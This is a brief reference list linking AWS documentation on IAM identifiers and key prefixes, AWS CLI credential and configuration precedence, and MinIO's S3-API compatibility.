- AWS — IAM identifiers and unique-ID (key) prefixes — https://docs.aws.amazon.com/IAM/latest/UserGuide/reference_identifiers.html
- AWS CLI — configuration and credential precedence (`--endpoint-url`, `--profile`) — https://docs.aws.amazon.com/cli/latest/userguide/cli-chap-configure.html
- MinIO — S3-API compatibility — https://min.io/docs/minio/linux/operations/concepts.html
